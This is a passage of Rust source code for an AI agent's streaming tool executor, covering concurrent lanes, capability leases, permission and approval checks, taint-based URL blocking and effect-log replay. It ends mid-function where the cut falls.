//! Mid-stream concurrent tool execution with conflict-lane serialization,
//! sibling shell cancellation, capability enforcement, and durable effect-log replay.

use crate::approval_broker::{ApprovalClaim, PendingState};
use crate::locks::{FileStampTracker, PathLockTable};
use crate::permissions::{
    ActionClass, ApprovalFingerprint, Danger, IntoPermissionPolicy, PermissionLayers,
    PermissionPolicy, PermissionPosture, PermissionRequest, SavedPermissionStore, Verdict,
    action_class_for_tool, action_key, classify_command,
};
use crate::policy::{HookDecision, LoopHook};
use crate::provider::ToolCall;
use crate::tool::{
    SessionApprovals, Tool, ToolContext, ToolEffectClass, ToolError, ToolOutput, ToolRegistry,
};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::borrow::Cow;
use std::collections::{BTreeMap, HashMap};
use std::fmt::Write as _;
use std::future::Future;
use std::path::PathBuf;
use std::sync::{Arc, Mutex as StdMutex};
use std::time::Instant;
use tokio::sync::{Semaphore, oneshot, watch};
use tokio::task::JoinHandle;
use tokio_util::sync::CancellationToken;
use tracing::{debug, warn};
use vikram_contracts::SideEffect;
use vikram_contracts::policy::{ActionKind, PermissionRequest as ContractPermissionRequest};
use vikram_contracts::trust::Trust;
use vikram_kernel::{
    ActivityState, ApprovalDecision, BlackboardTuple, CapabilityLease, EffectRegistration,
    EffectState, EntityActivityEvent, EventBus, EventMsg, KernelStore, PendingAwakeable,
    SessionBelief, SessionState, SharedBeliefStore, ToolReceipt, activity_for_tool,
    classify_session_entity, now_ms,
};
use vikram_policy::{
    TaintState, is_consequential_request, is_external_taint_source, is_private_read_source,
    is_url_visit_request,
};

tokio::task_local! {
    static ACTIVE_TURN_TAINT: Arc<StdMutex<TaintState>>;
}

/// Runs `fut` with `taint` scoped to the current Tokio task so `StreamingToolExecutor::new`
/// inherits the turn's shared [`TaintState`] without changing `StepParams`.
pub(crate) async fn scope_turn_taint<F: Future>(
    taint: Arc<StdMutex<TaintState>>,
    fut: F,
) -> F::Output {
    ACTIVE_TURN_TAINT.scope(taint, fut).await
}

pub const DEFAULT_MAX_CONCURRENCY: usize = 8;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExecutedToolResult {
    pub call_id: String,
    pub tool: String,
    pub output: ToolOutput,
    pub duration_ms: u64,
    pub artifact_uri: Option<String>,
    pub from_effect_log: bool,
    pub aborted: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ToolExecutionOutcome {
    pub result: ExecutedToolResult,
    pub effect_state: Option<EffectState>,
}

#[derive(Default)]
struct LaneState {
    last_exclusive: Option<watch::Receiver<bool>>,
    active_reads: Vec<watch::Receiver<bool>>,
}

struct TrackedTask {
    rx: oneshot::Receiver<ToolExecutionOutcome>,
    handle: Option<JoinHandle<()>>,
    completed: Option<ToolExecutionOutcome>,
}

struct GateDropGuard(Option<watch::Sender<bool>>);

impl Drop for GateDropGuard {
    fn drop(&mut self) {
        if let Some(tx) = self.0.take() {
            let _ = tx.send(true);
        }
    }
}

struct ActiveToolGuard {
    belief: Option<SharedBeliefStore>,
    session_id: String,
    epoch: u64,
    tool_name: String,
}

impl ActiveToolGuard {
    fn enter(
        belief: Option<SharedBeliefStore>,
        session_id: String,
        epoch: u64,
        tool_name: String,
    ) -> Self {
        if let Some(ref store) = belief {
            store.update(|snap| {
                let sess = snap
                    .active_sessions
                    .entry(session_id.clone())
                    .or_insert_with(|| SessionBelief {
                        session_id: session_id.clone(),
                        epoch,
                        state: SessionState::Running,
                        active_step: 0,
                        active_tools: Vec::new(),
                        summary: None,
                    });
                sess.active_tools.push(tool_name.clone());
            });
        }
        Self {
            belief,
            session_id,
            epoch,
            tool_name,
        }
    }
}

impl Drop for ActiveToolGuard {
    fn drop(&mut self) {
        if let Some(ref store) = self.belief {
            store.update(|snap| {
                if let Some(sess) = snap.active_sessions.get_mut(&self.session_id)
                    && let Some(pos) = sess.active_tools.iter().position(|t| t == &self.tool_name)
                {
                    sess.active_tools.remove(pos);
                    let _ = self.epoch;
                }
            });
        }
    }
}

/// Executes tool calls as soon as `ProviderEvent::ToolCallComplete` arrives mid-stream.
pub struct StreamingToolExecutor {
    session_id: String,
    epoch: u64,
    step_seq: u64,
    workspace_root: PathBuf,
    registry: Arc<ToolRegistry>,
    store: KernelStore,
    bus: EventBus,
    locks: Arc<PathLockTable>,
    stamps: Arc<FileStampTracker>,
    lease: CapabilityLease,
    approvals: SessionApprovals,
    permissions: PermissionPosture,
    permission_policy: PermissionPolicy,
    saved_permissions: Option<SavedPermissionStore>,
    belief: Option<SharedBeliefStore>,
    hooks: Vec<Arc<dyn LoopHook>>,
    taint: Arc<StdMutex<TaintState>>,
    parent_cancel: CancellationToken,
    exec_cancel: CancellationToken,
    shell_abort: CancellationToken,
    semaphore: Arc<Semaphore>,
    lanes: HashMap<String, LaneState>,
    last_global_barrier: Option<watch::Receiver<bool>>,
    all_gates: Vec<watch::Receiver<bool>>,
    tasks: Vec<TrackedTask>,
}

impl Drop for StreamingToolExecutor {
    fn drop(&mut self) {
        self.exec_cancel.cancel();
        self.shell_abort.cancel();
    }
}

impl StreamingToolExecutor {
    #[allow(clippy::too_many_arguments)]
    pub fn new(
        session_id: impl Into<String>,
        epoch: u64,
        step_seq: u64,
        workspace_root: PathBuf,
        registry: Arc<ToolRegistry>,
        store: KernelStore,
        bus: EventBus,
        locks: Arc<PathLockTable>,
        stamps: Arc<FileStampTracker>,
        lease: CapabilityLease,
        parent_cancel: CancellationToken,
        max_concurrency: usize,
    ) -> Self {
        let exec_cancel = parent_cancel.child_token();
        let shell_abort = exec_cancel.child_token();
        let taint = ACTIVE_TURN_TAINT
            .try_with(Arc::clone)
            .unwrap_or_else(|_| Arc::new(StdMutex::new(TaintState::new())));
        Self {
            session_id: session_id.into(),
            epoch,
            step_seq,
            workspace_root,
            registry,
            store,
            bus,
            locks,
            stamps,
            lease,
            approvals: SessionApprovals::new(),
            permissions: PermissionPosture::default(),
            permission_policy: PermissionPolicy::empty(),
            saved_permissions: None,
            belief: None,
            hooks: Vec::new(),
            taint,
            parent_cancel,
            exec_cancel,
            shell_abort,
            semaphore: Arc::new(Semaphore::new(max_concurrency.max(1))),
            lanes: HashMap::new(),
            last_global_barrier: None,
            all_gates: Vec::new(),
            tasks: Vec::new(),
        }
    }

    pub fn with_approvals(mut self, approvals: SessionApprovals) -> Self {
        self.approvals = approvals;
        self
    }

    pub fn with_permissions(mut self, permissions: PermissionPosture) -> Self {
        self.permissions = permissions;
        self
    }

    /// Install an ordered permission rule policy evaluated in addition to the posture.
    pub fn with_permission_policy(mut self, policy: PermissionPolicy) -> Self {
        self.permission_policy = policy;
        self
    }

    /// Install ordered rules (a rule list, `PermissionRules`, a policy, or `PermissionLayers`).
    pub fn with_permission_rules<P: IntoPermissionPolicy>(mut self, rules: P) -> Self {
        self.permission_policy = rules.into_permission_policy();
        self
    }

    /// Install layered defaults/agent/session/saved rules using OpenCode precedence.
    pub fn with_permission_layers(mut self, layers: PermissionLayers) -> Self {
        self.permission_policy = layers.into_permission_policy();
        self
    }

    /// Install a trusted project-scoped saved approval store. `AllowAlways` answers persist a
    /// saved rule here in addition to the existing kernel approval tuples.
    pub fn with_saved_permissions(mut self, store: SavedPermissionStore) -> Self {
        self.saved_permissions = Some(store);
        self
    }

    pub fn with_belief(mut self, belief: SharedBeliefStore) -> Self {
        self.belief = Some(belief);
        self
    }

    pub fn with_hooks(mut self, hooks: Vec<Arc<dyn LoopHook>>) -> Self {
        self.hooks = hooks;
        self
    }

    pub fn with_taint(mut self, taint: Arc<StdMutex<TaintState>>) -> Self {
        self.taint = taint;
        self
    }

    /// Enqueues a tool call immediately while the provider stream may still be active.
    pub async fn enqueue(&mut self, call: ToolCall) {
        let now = now_ms();
        if self.lease.is_expired(now) {
            self.record_immediate_denial(&call, "capability lease expired")
                .await;
            return;
        }
        if !self.lease.allows_tool(&call.name) {
            self.record_immediate_denial(
                &call,
                &format!("capability lease denies tool `{}`", call.name),
            )
            .await;
            return;
        }

        let Some(tool) = self.registry.get(&call.name) else {
            self.record_immediate_denial(&call, &format!("unknown tool `{}`", call.name))
                .await;
            return;
        };

        let effect_class = tool.effect_class(&call.arguments);
        let conflict_key = tool.conflict_key(&call.arguments);
        let is_shell = tool.is_shell();

        let (gate_tx, gate_rx) = watch::channel(false);
        let wait_gates = self.schedule_on_lanes(effect_class, conflict_key, gate_rx.clone());

        let (res_tx, res_rx) = oneshot::channel();
        let task_cancel = if is_shell {
            self.shell_abort.clone()
        } else {
            self.exec_cancel.clone()
        };

        let session_id = self.session_id.clone();
        let epoch = self.epoch;
        let step_seq = self.step_seq;
        let workspace_root = self.workspace_root.clone();
        let store = self.store.clone();
        let bus = self.bus.clone();
        let locks = self.locks.clone();
        let stamps = self.stamps.clone();
        let lease =
            if action_class_for_tool(&call.name, is_shell, effect_class) == ActionClass::Delegate {
                delegate_child_lease(&self.registry, self.permissions, &self.lease)
            } else {
                self.lease.clone()
            };
        let approvals = self.approvals.clone();
        let permissions = self.permissions;
        let permission_policy = self.permission_policy.clone();
        let saved_permissions = self.saved_permissions.clone();
        let belief = self.belief.clone();
        let hooks = self.hooks.clone();
        let taint = Arc::clone(&self.taint);
        let shell_abort = self.shell_abort.clone();
        let parent_cancel = self.parent_cancel.clone();
        let semaphore = self.semaphore.clone();
        // The fingerprint is registered before the call is queued for execution, so a
        // decision covers every call that was already queued when the operator answered.
        let fingerprint = ApprovalFingerprint::new(&self.session_id, &call.name, &call.arguments);
        let claim = self.approvals.pending_approvals().register(&fingerprint);

        let handle = tokio::spawn(async move {
            let _drop_guard = GateDropGuard(Some(gate_tx));
            let result = execute_task(
                call,
                tool,
                effect_class,
                is_shell,
                wait_gates,
                semaphore,
                task_cancel,
                shell_abort,
                parent_cancel,
                session_id,
                epoch,
                step_seq,
                workspace_root,
                store,
                bus,
                locks,
                stamps,
                lease,
                approvals,
                permissions,
                permission_policy,
                saved_permissions,
                belief,
                hooks,
                taint,
                claim,
            )
            .await;
            let _ = res_tx.send(result);
        });

        self.tasks.push(TrackedTask {
            rx: res_rx,
            handle: Some(handle),
            completed: None,
        });
    }

    /// Non-blocking check for any tool executions that have finished mid-stream.
    pub fn drain_completed(&mut self) -> Vec<ExecutedToolResult> {
        self.drain_completed_outcomes()
            .into_iter()
            .map(|outcome| outcome.result)
            .collect()
    }

    pub fn drain_completed_outcomes(&mut self) -> Vec<ToolExecutionOutcome> {
        let mut ready = Vec::new();
        for task in &mut self.tasks {
            if task.completed.is_some() {
                continue;
            }
            if let Ok(res) = task.rx.try_recv() {
                task.completed = Some(res.clone());
                ready.push(res);
            }
        }
        ready
    }

    /// Awaits all spawned tool executions and returns results in submission order.
    pub async fn finish_all(self) -> Vec<ExecutedToolResult> {
        self.finish_all_outcomes()
            .await
            .into_iter()
            .map(|outcome| outcome.result)
            .collect()
    }

    /// Awaits all spawned tool executions and exposes the journal state for each result.
    pub async fn finish_all_outcomes(mut self) -> Vec<ToolExecutionOutcome> {
        let mut results = Vec::with_capacity(self.tasks.len());
        for mut task in self.tasks.drain(..) {
            if let Some(done) = task.completed.take() {
                if let Some(handle) = task.handle.take() {
                    let _ = handle.await;
                }
                results.push(done);
                continue;
            }

            let res = match task.rx.await {
                Ok(res) => res,
                Err(_) => ToolExecutionOutcome {
                    result: ExecutedToolResult {
                        call_id: String::new(),
                        tool: String::new(),
                        output: ToolOutput::error("tool task panicked or dropped"),
                        duration_ms: 0,
                        artifact_uri: None,
                        from_effect_log: false,
                        aborted: true,
                    },
                    effect_state: None,
                },
            };
            if let Some(handle) = task.handle.take() {
                let _ = handle.await;
            }
            results.push(res);
        }
        results
    }

    /// Cancels all in-flight tool executions and awaits their teardown.
    pub async fn abort_all(self) {
        self.exec_cancel.cancel();
        let _ = self.finish_all().await;
    }

    async fn record_immediate_denial(&mut self, call: &ToolCall, reason: &str) {
        let _ = self
            .bus
            .publish(
                &self.session_id,
                self.epoch,
                EventMsg::ToolCallAborted {
                    call_id: call.id.clone(),
                    tool: call.name.clone(),
                    reason: reason.to_owned(),
                },
            )
            .await;

        let (_tx, rx) = oneshot::channel();
        self.tasks.push(TrackedTask {
            rx,
            handle: None,
            completed: Some(ToolExecutionOutcome {
                result: ExecutedToolResult {
                    call_id: call.id.clone(),
                    tool: call.name.clone(),
                    output: ToolOutput::error(reason),
                    duration_ms: 0,
                    artifact_uri: None,
                    from_effect_log: false,
                    aborted: true,
                },
                effect_state: None,
            }),
        });
    }

    fn schedule_on_lanes(
        &mut self,
        effect_class: ToolEffectClass,
        conflict_key: Option<String>,
        gate_rx: watch::Receiver<bool>,
    ) -> Vec<watch::Receiver<bool>> {
        let mut wait_gates = Vec::new();
        if let Some(barrier) = &self.last_global_barrier {
            wait_gates.push(barrier.clone());
        }

        match (effect_class, conflict_key) {
            (ToolEffectClass::PureRead, None) | (ToolEffectClass::IdempotentDryRun, None) => {}
            (ToolEffectClass::PureRead, Some(key)) => {
                let lane = self.lanes.entry(key).or_default();
                if let Some(prev) = &lane.last_exclusive {
                    wait_gates.push(prev.clone());
                }
                lane.active_reads.push(gate_rx.clone());
            }
            (ToolEffectClass::IdempotentDryRun, Some(key))
            | (ToolEffectClass::Mutating, Some(key)) => {
                let lane = self.lanes.entry(key).or_default();
                if let Some(prev) = &lane.last_exclusive {
                    wait_gates.push(prev.clone());
                }
                wait_gates.append(&mut lane.active_reads);
                lane.last_exclusive = Some(gate_rx.clone());
            }
            (ToolEffectClass::Mutating, None) => {
                wait_gates.extend(self.all_gates.iter().cloned());
                self.last_global_barrier = Some(gate_rx.clone());
            }
        }

        self.all_gates.push(gate_rx);
        wait_gates
    }
}

#[allow(clippy::too_many_arguments)]
async fn execute_task(
    mut call: ToolCall,
    tool: Arc<dyn Tool>,
    effect_class: ToolEffectClass,
    is_shell: bool,
    wait_gates: Vec<watch::Receiver<bool>>,
    semaphore: Arc<Semaphore>,
    task_cancel: CancellationToken,
    shell_abort: CancellationToken,
    parent_cancel: CancellationToken,
    session_id: String,
    epoch: u64,
    step_seq: u64,
    workspace_root: PathBuf,
    store: KernelStore,
    bus: EventBus,
    locks: Arc<PathLockTable>,
    stamps: Arc<FileStampTracker>,
    lease: CapabilityLease,
    approvals: SessionApprovals,
    permissions: PermissionPosture,
    permission_policy: PermissionPolicy,
    saved_permissions: Option<SavedPermissionStore>,
    belief: Option<SharedBeliefStore>,
    hooks: Vec<Arc<dyn LoopHook>>,
    taint: Arc<StdMutex<TaintState>>,
    mut claim: ApprovalClaim,
) -> ToolExecutionOutcome {
    for gate in wait_gates {
        if !wait_gate(gate, &task_cancel).await {
            return abort_result(&call, &session_id, epoch, &bus, "cancelled while queued").await;
        }
    }

    let _permit = tokio::select! {
        _ = task_cancel.cancelled() => {
            return abort_result(&call, &session_id, epoch, &bus, "cancelled before permit").await;
        }
        permit = semaphore.acquire_owned() => {
            match permit {
                Ok(p) => p,
                Err(_) => {
                    return abort_result(&call, &session_id, epoch, &bus, "executor semaphore closed").await;
                }
            }
        }
    };

    if task_cancel.is_cancelled() {
        return abort_result(&call, &session_id, epoch, &bus, "cancelled").await;
    }

    for hook in &hooks {
        match hook.on_pre_tool_use(&session_id, &mut call).await {
            Ok(HookDecision::Continue) | Ok(HookDecision::ForceContinue(_)) => {}
            Ok(HookDecision::ModifyText(text)) => {
                if let Ok(parsed) = serde_json::from_str::<serde_json::Value>(&text) {
                    call.arguments = parsed;
                }
            }
            Ok(HookDecision::Deny(reason)) => {
                return abort_result(
                    &call,
                    &session_id,
                    epoch,
                    &bus,
                    &format!("denied by hook: {reason}"),
                )
                .await;
            }
            Err(err) => {
                return abort_result(
                    &call,
                    &session_id,
                    epoch,
                    &bus,
                    &format!("pre_tool_use hook error: {err}"),
                )
                .await;
            }
        }
    }

    if let Err(reason) = tool.validate_input(&call.arguments) {
        let msg = format!("invalid tool arguments: {reason}");
        let _ = bus
            .publish(
                &session_id,
                epoch,
                EventMsg::ToolCallCompleted {
                    call_id: call.id.clone(),
                    tool: call.name.clone(),
                    ok: false,
                    duration_ms: 0,
                    artifact_uri: None,
                    output_preview: Some(msg.clone()),
                },
            )
            .await;
        return ToolExecutionOutcome {
            result: ExecutedToolResult {
                call_id: call.id,
                tool: call.name,
                output: ToolOutput::error(msg),
                duration_ms: 0,
                artifact_uri: None,
                from_effect_log: false,
                aborted: false,
            },
            effect_state: None,
        };
    }

    let summary = summarize_tool_call(&call.name, &call.arguments);
    let _ = bus
        .publish(
            &session_id,
            epoch,
            EventMsg::ToolCallStarted {
                call_id: call.id.clone(),
                tool: call.name.clone(),
                effect_class: effect_class.as_str().to_owned(),
                summary: summary.clone(),
                input_preview: format_tool_input_preview(&call.name, &call.arguments),
            },
        )
        .await;
    publish_tool_activity(
        &bus,
        &session_id,
        epoch,
        &call.name,
        summary.or_else(|| Some(call.name.clone())),
    )
    .await;

    let canonical_args = canonical_json(&call.arguments);
    let mut effect_key = None;
    if effect_class == ToolEffectClass::Mutating {
        let key = derive_effect_key(&call.name, &call.arguments);
        let intent = serde_json::json!({
            "tool": call.name,
            "arguments": call.arguments,
        });
        match store
            .begin_effect(&session_id, step_seq, &key, &intent, now_ms())
            .await
        {
            Ok(EffectRegistration::Started(_)) => effect_key = Some(key),
            Ok(EffectRegistration::Existing(entry)) => {
                return match entry.state {
                    EffectState::Settled => {
                        let cached_output = entry
                            .result
                            .as_ref()
                            .and_then(|result| {
                                serde_json::from_value::<ToolOutput>(result.clone()).ok()
                            })
                            .ok_or_else(|| {
                                warn!(
                                    tool = %call.name,
                                    step_seq,
                                    "settled effect entry has no valid tool result"
                                );
                                "effect state: settled; stored result is unavailable"
                            });
                        match cached_output {
                            Ok(cached_output) => {
                                debug!(
                                    tool = %call.name,
                                    step_seq,
                                    "replaying settled mutating tool result"
                                );
                                let output_preview =
                                    format_tool_output_preview(&cached_output.text);
                                let _ = bus
                                    .publish(
                                        &session_id,
                                        epoch,
                                        EventMsg::ToolCallCompleted {
                                            call_id: call.id.clone(),
                                            tool: call.name.clone(),
                                            ok: !cached_output.is_error,
                                            duration_ms: 0,
                                            artifact_uri: None,
                                            output_preview,
                                        },
                                    )
                                    .await;
                                publish_entity_activity(
                                    &bus,
                                    &session_id,
                                    epoch,
                                    ActivityState::Thinking,
                                    None,
                                )
                                .await;
                                ToolExecutionOutcome {
                                    result: ExecutedToolResult {
                                        call_id: call.id,
                                        tool: call.name,
                                        output: cached_output,
                                        duration_ms: 0,
                                        artifact_uri: None,
                                        from_effect_log: true,
                                        aborted: false,
                                    },
                                    effect_state: Some(EffectState::Settled),
                                }
                            }
                            Err(reason) => {
                                blocked_effect_outcome(
                                    &call,
                                    &session_id,
                                    epoch,
                                    &bus,
                                    entry.state,
                                    reason,
                                )
                                .await
                            }
                        }
                    }
                    EffectState::Pending | EffectState::Unknown => {
                        let reason = format!(
                            "effect state: {}; refusing to execute the mutating tool again",
                            effect_state_label(entry.state)
                        );
                        blocked_effect_outcome(
                            &call,
                            &session_id,
                            epoch,
                            &bus,
                            entry.state,
                            &reason,
                        )
                        .await
                    }
                };
            }
            Err(err) => {
                warn!(tool = %call.name, step_seq, error = %err, "failed to record effect intent");
                return blocked_effect_outcome(
                    &call,
                    &session_id,
                    epoch,
                    &bus,
                    EffectState::Unknown,
                    &format!("failed to record effect intent: {err}"),
                )
                .await;
            }
        }
    }

    let _active_guard =
        ActiveToolGuard::enter(belief.clone(), session_id.clone(), epoch, call.name.clone());

    // Saved answers are scoped to the exact action, so approving `git status` never silently
    // approves `git push --force`. Legacy whole-tool rules still answer ordinary asks (they are
    // reported separately) but deliberately cannot lift the destructive floor.
    let action = action_key(&call.name, &call.arguments);
    let action_approved = approvals.is_action_approved(&action).await;
    let tool_approved = approvals.is_tool_approved(&call.name).await;
    // The permission posture, judged independently of confinement: a denial ends this call
    // here; an ask is fed into the same approval flow a tool raises itself, so the
    // once/session/always handling stays in one place.
    let taint_resource = extract_resource_for_taint(&call);
    let request = permission_request_for(
        &call,
        effect_class,
        is_shell,
        action_approved,
        tool_approved,
    );
    let rule_resource = taint_resource.as_deref().unwrap_or_default();
    let effective_verdict =
        permissions.judge_with_rules(&request, &call.name, rule_resource, &permission_policy);
    let (is_tainted_or_private, is_tainted, url_allowed) = {
        let guard = taint.lock().unwrap_or_else(|e| e.into_inner());
        let contract_req = contract_permission_request_for(
            &call,
            effect_class,
            is_shell,
            &request,
            taint_resource.as_deref(),
            guard.tainted,
        );
        let url_ok = if is_url_visit_request(&contract_req) {
            guard.may_visit(&contract_req.resource)
        } else {
            true
        };
        (guard.is_tainted_or_private(), guard.tainted, url_ok)
    };
    let contract_req = contract_permission_request_for(
        &call,
        effect_class,
        is_shell,
        &request,
        taint_resource.as_deref(),
        is_tainted,
    );
    if !url_allowed {
        let reason = format!(
            "taint guard blocked unseen URL `{}` while session is tainted or private",
            contract_req.resource
        );
        if let Some(key) = effect_key.as_deref() {
            return abort_started_effect(
                &call,
                &session_id,
                epoch,
                &bus,
                &store,
                step_seq,
                key,
                &reason,
            )
            .await;
        }
        return abort_result(&call, &session_id, epoch, &bus, &reason).await;
    }
    let taint_downgrade = permissions != PermissionPosture::Bypass
        && is_tainted_or_private
        && is_consequential_request(&contract_req);
    // A whole-tool approval answers ordinary asks only: it never settles a destructive one,
    // which needs the operator's answer for that exact action. When tainted or private,
    // consequential standing approvals are downgraded to require explicit approval.
    let initial_pre_approved = !taint_downgrade
        && (action_approved || (tool_approved && request.danger != Danger::Destructive));
    let posture_preview = match effective_verdict {
        Verdict::Allow if taint_downgrade => {
            Some(format!("[taint-downgraded] {}", posture_preview_for(&call)))
        }
        Verdict::Allow => None,
        Verdict::Ask => Some(posture_preview_for(&call)),
        Verdict::Deny(reason) => {
            if let Some(key) = effect_key.as_deref() {
                return abort_started_effect(
                    &call,
                    &session_id,
                    epoch,
                    &bus,
                    &store,
                    step_seq,
                    key,
                    reason,
                )
                .await;
            }
            return abort_result(&call, &session_id, epoch, &bus, reason).await;
        }
    };
    // An unattended posture that allowed the call also answers for the tool, so a tool does
    // not re-ask the question the posture already settled.
    let posture_pre_approved = !taint_downgrade
        && (initial_pre_approved || (posture_preview.is_none() && permissions.is_unattended()));
    let ctx = ToolContext {
        session_id: session_id.clone(),
        step_seq,
        workspace_root: workspace_root.clone(),
        cancel: task_cancel.clone(),
        store: store.clone(),
        locks,
        stamps,
        lease: lease.clone(),
        pre_approved: posture_pre_approved,
    };

    let started = Instant::now();
    let exec_result = match &posture_preview {
        Some(preview) => Err(ToolError::ApprovalRequired {
            preview: preview.clone(),
        }),
        None => {
            tokio::select! {
                _ = task_cancel.cancelled() => Err(ToolError::Cancelled),
                res = tool.execute(call.arguments.clone(), ctx.clone()) => res,
            }
        }
    };

    let mut output = match exec_result {
        Ok(out) => out,
        Err(ToolError::Cancelled) => {
            if is_shell && !parent_cancel.is_cancelled() && !shell_abort.is_cancelled() {
                shell_abort.cancel();
            }
            if let Some(key) = effect_key.as_deref() {
                return abort_started_effect(
                    &call,
                    &session_id,
                    epoch,
                    &bus,
                    &store,
                    step_seq,
                    key,
                    "cancelled during execution",
                )
                .await;
            }
            return abort_result(
                &call,
                &session_id,
                epoch,
                &bus,
                "cancelled during execution",
            )
            .await;
        }
        Err(ToolError::ApprovalRequired { preview }) => {
            if initial_pre_approved {
                ToolOutput::error(format!(
                    "approval still required after pre-approval: {preview}"
                ))
            } else if !taint_downgrade
                && (approvals.is_action_approved(&action).await
                    || (request.danger != Danger::Destructive
                        && approvals.is_tool_approved(&call.name).await))
            {
                let mut approved_ctx = ctx.clone();
                approved_ctx.pre_approved = true;
                match run_with_cancel(&*tool, &call, approved_ctx, &task_cancel).await {
                    Ok(out) => out,
                    Err(ToolError::Cancelled) => {
                        if is_shell && !parent_cancel.is_cancelled() && !shell_abort.is_cancelled()
                        {
                            shell_abort.cancel();
                        }
                        if let Some(key) = effect_key.as_deref() {
                            return abort_started_effect(
                                &call,
                                &session_id,
                                epoch,
                                &bus,
                                &store,
                                step_seq,
                                key,
                                "cancelled during execution",
                            )
                            .await;
                        }
                        return abort_result(
                            &call,
                            &session_id,
                            epoch,
                            &bus,
                            "cancelled during execution",
                        )
                        .await;
                    }
                    Err(err) => ToolOutput::error(err.to_string()),
                }
            } else {
                let mut pre_approval_denied: Option<String> = None;
                for hook in &hooks {
                    if let Ok(HookDecision::Deny(reason)) = hook
                        .on_pre_approval(&session_id, &call.name, &preview)
                        .await
                    {
                        pre_approval_denied = Some(reason);
                        break;
                    }
                }
                if let Some(reason) = pre_approval_denied {
                    ToolOutput::error(format!("approval denied by hook: {reason}"))
                } else {
                    match resolve_tool_approval(
                        &call,
                        &preview,
                        &session_id,
                        epoch,
                        &workspace_root,
                        &store,
                        &bus,
                        &belief,
                        &approvals,
                        &task_cancel,
                        &mut claim,
                        &rule_resource,
                        saved_permissions.as_ref(),
                    )
                    .await
                    {
                        Ok(Some(approved_out)) => {
                            for hook in &hooks {
                                let _ = hook.on_post_approval(&session_id, &call.name, false).await;
                            }
                            approved_out
                        }
                        Ok(None) => {
                            for hook in &hooks {
                                let _ = hook.on_post_approval(&session_id, &call.name, true).await;
                            }
                            let mut approved_ctx = ctx.clone();
                            approved_ctx.pre_approved = true;
                            match run_with_cancel(&*tool, &call, approved_ctx, &task_cancel).await {
                                Ok(out) => out,
                                Err(ToolError::Cancelled) => {
                                    if is_shell
                                        && !parent_cancel.is_cancelled()
                                        && !shell_abort.is_cancelled()
                                    {
                                        shell_abort.cancel();
                                    }
                                    if let Some(key) = effect_key.as_deref() {
                                        return abort_started_effect(
                                            &call,
                                            &session_id,
                                            epoch,
                                            &bus,
                                            &store,
                                            step_seq,
                                            key,
                                            "cancelled during execution",
                                        )
                                        .await;
                                    }
                                    return abort_result(
                                        &call,
                                        &session_id,
                                        epoch,
                                        &bus,
                                        "cancelled during execution",
                                    )
                                    .await;
                                }
                                Err(err) => ToolOutput::error(err.to_string()),
                            }
                        }
                        Err(ApprovalOutcome::Cancelled) => {
                            for hook in &hooks {
                                let _ = hook.on_post_approval(&session_id, &call.name, false).await;
                            }
                            if is_shell
                                && !parent_cancel.is_cancelled()
                                && !shell_abort.is_cancelled()
                            {
                                shell_abort.cancel();
                            }
                            if let Some(key) = effect_key.as_deref() {
                                return abort_started_effect(
                                    &call,
                                    &session_id,
                                    epoch,
                                    &bus,
                                    &store,
                                    step_seq,
                                    key,
                                    "cancelled while awaiting approval",
                                )
                                .await;
                            }
                            return abort_result(
                                &call,
                                &session_id,
                                epoch,
                                &bus,
                                "cancelled while awaiting approval",
                            )
                            .await;
                        }
                        Err(ApprovalOutcome::Failed(msg)) => {
                            for hook in &hooks {
                                let _ = hook.on_post_approval(&session_id, &call.name, false).await;
                            }
                            ToolOutput::error(msg)
                        }
                    }
                }
            }
        }
        Err(err) => ToolOutput::error(err.to_string()),
    };
    let duration_ms = started.elapsed().as_millis() as u64;

    if let Err(reason) = tool.validate_output(&output) {
        output = ToolOutput::error(format!("tool output failed schema validation: {reason}"));
    }

    for hook in &hooks {
        match hook.on_post_tool_use(&session_id, &call, &mut output).await {
            Ok(HookDecision::Continue) | Ok(HookDecision::ForceContinue(_)) => {}
            Ok(HookDecision::ModifyText(text)) => {
                output.text = text;
            }
            Ok(HookDecision::Deny(reason)) => {
                output = ToolOutput::error(reason);
            }
            Err(err) => {
                warn!(tool = %call.name, error = %err, "post_tool_use hook error");
            }
        }
    }

    if is_shell && output.is_error && !parent_cancel.is_cancelled() {
        shell_abort.cancel();
    }

    let receipt = ToolReceipt::compute(
        &lease.lease_id,
        &call.name,
        canonical_args.as_bytes(),
        output.text.as_bytes(),
        now_ms(),
        !output.is_error,
    );
    if let Err(err) = store.record_tool_receipt(&session_id, &receipt).await {
        warn!(tool = %call.name, error = %err, "failed to record tool receipt");
    }

    let effect_state = if let Some(key) = effect_key.as_deref() {
        if output.is_error {
            let reason = output.text.clone();
            let state = mark_effect_unknown(&store, &session_id, step_seq, key, &reason).await;
            output.text = format!(
                "effect state: {}; {}",
                effect_state_label(state),
                output.text
            );
            Some(state)
        } else {
            match serde_json::to_value(&output) {
                Ok(result) => match store
                    .settle_effect(&session_id, step_seq, key, &result, now_ms())
                    .await
                {
                    Ok(entry) => Some(entry.state),
                    Err(err) => {
                        warn!(tool = %call.name, error = %err, "failed to settle effect");
                        let state = mark_effect_unknown(
                            &store,
                            &session_id,
                            step_seq,
                            key,
                            &format!("failed to settle effect: {err}"),
                        )
                        .await;
                        output.text = format!(
                            "effect state: {}; failed to settle effect: {err}",
                            effect_state_label(state)
                        );
                        output.is_error = true;
                        Some(state)
                    }
                },
                Err(err) => {
                    warn!(tool = %call.name, error = %err, "failed to serialize effect result");
                    let state = mark_effect_unknown(
                        &store,
                        &session_id,
                        step_seq,
                        key,
                        &format!("failed to serialize effect result: {err}"),
                    )
                    .await;
                    output.text = format!(
                        "effect state: {}; failed to serialize effect result: {err}",
                        effect_state_label(state)
                    );
                    output.is_error = true;
                    Some(state)
                }
            }
        }
    } else {
        None
    };

    let aborted = false;
    {
        let mut guard = taint.lock().unwrap_or_else(|e| e.into_inner());
        if is_external_taint_source(&call.name) {
            guard.mark_tainted();
        }
        if is_private_read_source(&call.name, taint_resource.as_deref()) {
            guard.mark_private();
        }
        guard.observe_tool_output(&call.name, taint_resource.as_deref(), &output.text);
    }
    let output_preview = format_tool_output_preview(&output.text);

    let mut artifact_uri = None;
    let max_chars = tool.max_inline_chars();
    if output.text.chars().count() > max_chars {
        match store.put_artifact(output.text.as_bytes()).await {
            Ok(uri) => {
                let preview = truncate_chars(&output.text, max_chars);
                output.text = format!("{preview}\n... [truncated; full output stored at {uri}]");
                artifact_uri = Some(uri);
            }
            Err(err) => {
